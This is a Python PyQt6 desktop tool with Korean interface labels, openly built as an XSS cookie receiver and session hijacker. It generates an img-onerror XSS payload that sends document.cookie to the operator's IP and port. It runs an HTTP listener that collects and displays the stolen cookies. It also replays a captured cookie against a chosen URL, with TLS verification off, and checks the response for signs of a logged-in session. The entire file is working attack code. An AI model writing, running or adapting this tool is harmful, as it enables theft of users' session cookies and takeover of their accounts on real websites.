#!/usr/bin/env python3
import sys
import threading
import socket
import urllib.parse as up
import requests
from datetime import datetime
from http.server import HTTPServer, BaseHTTPRequestHandler

from PyQt6.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout,
    QLabel, QPushButton, QLineEdit, QTextEdit, QTreeWidget, QTreeWidgetItem,
    QMessageBox, QSplitter, QFrame
)
from PyQt6.QtCore import Qt, QMetaObject, pyqtSlot
from PyQt6.QtGui import QFont, QColor

# ── 디자인 색상 테마 ──────────────────────────────────────────
BG      = "#0d1117"
BG2     = "#161b22"
BG3     = "#21262d"
ACCENT  = "#00ff88"
TEXT    = "#e6edf3"
TEXT_DIM= "#7d8590"
BORDER  = "#30363d"
RED     = "#ff4444"
YELLOW  = "#ffd700"

class XssReceiverDashboard(QMainWindow):
    def __init__(self):
        super().__init__()
        self._cookie_server = None
        self._srv_thread = None
        self._stolen_data = None
        self.init_ui()

    def init_ui(self):
        self.setWindowTitle("cookie_receiver")
        self.resize(1100, 700)
        self.setStyleSheet(f"""
            QMainWindow, QWidget {{ background-color: {BG}; color: {TEXT}; }}
            QLineEdit, QTextEdit, QTreeWidget {{ 
                background-color: {BG2}; color: {TEXT}; border: 1px solid {BORDER}; border-radius: 4px; padding: 6px;
            }}
            QPushButton {{ 
                background-color: {BG3}; color: {TEXT}; border: 1px solid {BORDER}; border-radius: 4px; padding: 6px 12px; font-weight: bold;
            }}
            QPushButton:hover {{ background-color: {BORDER}; }}
            QPushButton:disabled {{ color: {TEXT_DIM}; background-color: {BG}; }}
            QHeaderView::section {{ background-color: {BG3}; color: {TEXT}; border: 1px solid {BORDER}; padding: 4px; }}
        """)

        main_widget = QWidget()
        main_layout = QVBoxLayout(main_widget)

        # ── 상단 제어 바 (포트 및 서버 설정) ──────────────────────────────────
        top_bar = QHBoxLayout()
        top_bar.addWidget(QLabel("수신 포트:"))
        self.port_entry = QLineEdit("8877")
        self.port_entry.setFixedWidth(80)
        top_bar.addWidget(self.port_entry)

        self.btn_start = QPushButton("서버 시작")
        self.btn_start.clicked.connect(self.start_server)
        top_bar.addWidget(self.btn_start)

        self.btn_stop = QPushButton("서버 중지")
        self.btn_stop.setEnabled(False)
        self.btn_stop.clicked.connect(self.stop_server)
        top_bar.addWidget(self.btn_stop)

        self.status_label = QLabel("● 중지됨")
        self.status_label.setStyleSheet(f"color: {TEXT_DIM}; font-weight: bold; margin-left: 10px;")
        top_bar.addWidget(self.status_label)
        top_bar.addStretch()
        main_layout.addLayout(top_bar)

        # ── 페이로드 안내 뷰어 ─────────────────────────────────────────────
        main_layout.addWidget(QLabel("실시간 연동 외부 수신용 페이로드 (서버 구동 시 자동 반영):"))
        self.payload_view = QLineEdit()
        self.payload_view.setReadOnly(True)
        self.payload_view.setStyleSheet(f"color: {ACCENT}; font-family: 'Consolas'; font-size: 11px;")
        main_layout.addWidget(self.payload_view)

        # ── 메인 상하 분할 레이아웃 ──────────────────────────────────────────
        main_splitter = QSplitter(Qt.Orientation.Vertical)

        # [상단 박스] 수신 목록 (트리뷰)
        self.tree = QTreeWidget()
        self.tree.setColumnCount(3)
        self.tree.setHeaderLabels(["수신 시간", "출처 IP (Target)", "탈취된 데이터 요약 (클릭 시 하단 우측 창에 전체 출력)"])
        self.tree.setColumnWidth(0, 120)
        self.tree.setColumnWidth(1, 150)
        self.tree.itemClicked.connect(self.on_item_clicked)
        main_splitter.addWidget(self.tree)

        # [하단 박스] 검증 패널 + 실시간 로그 + 데이터 상세 뷰어 (가로 3단 분할 구성)
        bottom_frame = QFrame()
        bottom_layout = QHBoxLayout(bottom_frame)
        bottom_layout.setContentsMargins(0, 5, 0, 0)

        bottom_splitter = QSplitter(Qt.Orientation.Horizontal)

        # 단 1: 세션 하이재킹 제어 패널
        panel_widget = QWidget()
        panel_layout = QVBoxLayout(panel_widget)
        panel_layout.setContentsMargins(0, 0, 5, 0)
        
        panel_layout.addWidget(QLabel("⚙️ 세션 유효성 검증 테스트"))
        self.hijack_url = QLineEdit()
        self.hijack_url.setPlaceholderText("대상 URL (http://...)")
        panel_layout.addWidget(self.hijack_url)
        
        self.hijack_cookie = QLineEdit()
        self.hijack_cookie.setPlaceholderText("검증할 세션 쿠키 문자열")
        panel_layout.addWidget(self.hijack_cookie)
        
        self.btn_hijack = QPushButton("유효성 테스트 실행")
        self.btn_hijack.clicked.connect(self.run_hijack)
        panel_layout.addWidget(self.btn_hijack)
        panel_layout.addStretch()
        bottom_splitter.addWidget(panel_widget)

        # 단 2: 실시간 요약 연결 로그 창
        log_widget = QWidget()
        log_layout = QVBoxLayout(log_widget)
        log_layout.setContentsMargins(5, 0, 5, 0)
        log_layout.addWidget(QLabel("📋 실시간 연결 로그"))
        self.log_output = QTextEdit()
        self.log_output.setReadOnly(True)
        self.log_output.setFont(QFont("Consolas", 9))
        log_layout.addWidget(self.log_output)
        bottom_splitter.addWidget(log_widget)

        # 단 3: [★ 신규] 복붙 전용 데이터 상세 출력창
        detail_widget = QWidget()
        detail_layout = QVBoxLayout(detail_widget)
        detail_layout.setContentsMargins(5, 0, 0, 0)
        detail_layout.addWidget(QLabel("🔍 선택 데이터 전체보기 (드래그 및 복사 용이)"))
        self.detail_output = QTextEdit()
        self.detail_output.setReadOnly(True)
        self.detail_output.setFont(QFont("Consolas", 10))
        self.detail_output.setStyleSheet(f"background-color: #1c2128; color: {ACCENT}; border: 1px solid {BORDER};")
        detail_layout.addWidget(self.detail_output)
        bottom_splitter.addWidget(detail_widget)

        # 3단 가로 비율 조정
        bottom_splitter.setSizes([250, 425, 425])
        bottom_layout.addWidget(bottom_splitter)
        
        main_splitter.addWidget(bottom_frame)
        # 상하 비율 조정
        main_splitter.setSizes([350, 300])
        main_layout.addWidget(main_splitter)

        self.setCentralWidget(main_widget)
        self.update_payload_preview("127.0.0.1", "8877")

    def _log(self, text, color_hex="#e6edf3"):
        self.log_output.append(f"<span style='color:{color_hex};'>{text}</span>")

    def get_local_ip(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except Exception:
            return "127.0.0.1"

    def update_payload_preview(self, ip, port):
        payload = f'<img src=x onerror="window.alert=function(msg){{fetch(\'http://{ip}:{port}/?c=\'+encodeURIComponent(msg))}}; alert(document.cookie);">'
        self.payload_view.setText(payload)

    # ── 트리뷰 아이템 클릭 시 핸들러 (입력창 자동완성 및 복사뷰어 바인딩) ────────────────
    def on_item_clicked(self, item):
        captured_text = item.text(2)
        if captured_text and captured_text != "(없음)":
            # 1. 검증 입력란 세팅
            self.hijack_cookie.setText(captured_text)
            # 2. 우측 상세창 대형 화면 출력 (복사 붙여넣기 편리하도록 구성)
            self.detail_output.setPlainText(captured_text)

    # ── 외부 수신 서버 엔진 영역 ───────────────────────────────────────────
    def start_server(self):
        try:
            port = int(self.port_entry.text().strip() or 8877)
        except ValueError:
            QMessageBox.critical(self, "오류", "올바른 포트 번호를 입력해줘.")
            return

        toolkit = self

        class CookieHandler(BaseHTTPRequestHandler):
            def do_GET(self):
                self.send_response(200)
                self.send_header('Content-Type', 'image/gif')
                self.send_header('Access-Control-Allow-Origin', '*')
                self.send_header('Access-Control-Allow-Methods', 'GET, OPTIONS')
                self.end_headers()
                
                transparent_gif = b'\x47\x49\x46\x38\x39\x61\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00\x21\xf9\x04\x01\x00\x00\x00\x00\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00\x3b'
                self.wfile.write(transparent_gif)

                parsed = up.urlparse(self.path)
                qs = up.parse_qs(parsed.query)
                
                content = "(없음)"
                if "c" in qs:
                    content = qs.get("c")[0]
                elif "data" in qs:
                    content = qs.get("data")[0]

                ip = self.client_address[0]
                now = datetime.now().strftime("%H:%M:%S")

                toolkit._stolen_data = (now, ip, content)
                QMetaObject.invokeMethod(
                    toolkit, "on_cookie_received",
                    Qt.ConnectionType.QueuedConnection
                )

            def log_message(self, *args): pass

        try:
            self._cookie_server = HTTPServer(("0.0.0.0", port), CookieHandler)
            self._srv_thread = threading.Thread(target=self._cookie_server.serve_forever, daemon=True)
            self._srv_thread.start()

            self.status_label.setText(f"● 외부 수신 대기 중 (포트:{port})")
            self.status_label.setStyleSheet(f"color: {ACCENT}; font-weight: bold; margin-left: 10px;")
            self.btn_start.setEnabled(False)
            self.btn_stop.setEnabled(True)
            
            my_ip = self.get_local_ip()
            self.update_payload_preview(my_ip, str(port))
            self._log(f"[*] 외부 수신 서버 오픈 완료 (IP: {my_ip} | PORT: {port})", ACCENT)
        except Exception as e:
            QMessageBox.critical(self, "오류", f"서버 실행 실패: {e}")

    def stop_server(self):
        if self._cookie_server:
            self._cookie_server.shutdown()
            self._cookie_server = None
        self.status_label.setText("● 중지됨")
        self.status_label.setStyleSheet(f"color: {TEXT_DIM}; font-weight: bold; margin-left: 10px;")
        self.btn_start.setEnabled(True)
        self.btn_stop.setEnabled(False)
        self._log("[-] 외부 수신 서버를 종료했어.", TEXT_DIM)

    @pyqtSlot()
    def on_cookie_received(self):
        now, ip, content = getattr(self, "_stolen_data", ("", "", ""))
        self._log(f"[수신] 시각: {now} | IP: {ip} | 데이터 길이: {len(content)} bytes", YELLOW)
        
        item = QTreeWidgetItem([now, ip, content])
        item.setForeground(0, QColor(YELLOW))
        item.setForeground(2, QColor(ACCENT))
        self.tree.addTopLevelItem(item)
        self.tree.scrollToBottom()

    # ── 검증 및 하이재킹 모의 시뮬레이션 영역 ─────────────────────────────────
    def run_hijack(self):
        url = self.hijack_url.text().strip()
        cookie = self.hijack_cookie.text().strip()
        if not url or not cookie:
            QMessageBox.critical(self, "알림", "URL과 검증할 쿠키 데이터를 세팅해줘.")
            return
        if not url.startswith("http"):
            url = "http://" + url
            
        threading.Thread(target=self.hijack_worker, args=(url, cookie), daemon=True).start()

    def hijack_worker(self, url, cookie):
        try:
            session = requests.Session()
            session.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
            session.headers["Cookie"] = cookie
            
            self._log(f"\n[+] 세션 검증 시도 -> {url}")
            r = session.get(url, timeout=7, verify=False)
            
            self._log(f"    - 응답 상태 코드: {r.status_code}")
            self._log(f"    - 본문 크기: {len(r.text)} bytes")

            indicators = ["logout", "로그아웃", "my account", "마이페이지", "welcome", "환영", "dashboard", "관리자"]
            matched = [ind for ind in indicators if ind in r.text.lower()]
            if matched:
                self._log(f"    [✓ 검증 성공] 주요 키워드 발견: {', '.join(matched)}", ACCENT)
            else:
                self._log("    [-] 응답 내 지표 확인 안 됨 (수동 본문 분석 필요)", TEXT_DIM)
                
            preview = r.text[:180].replace("\n", " ")
            self._log(f"    - 본문 미리보기: {preview}...", TEXT_DIM)
        except Exception as e:
            self._log(f"    [X] 요청 에러: {e}", RED)

if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = XssReceiverDashboard()
    window.show()
    sys.exit(app.exec())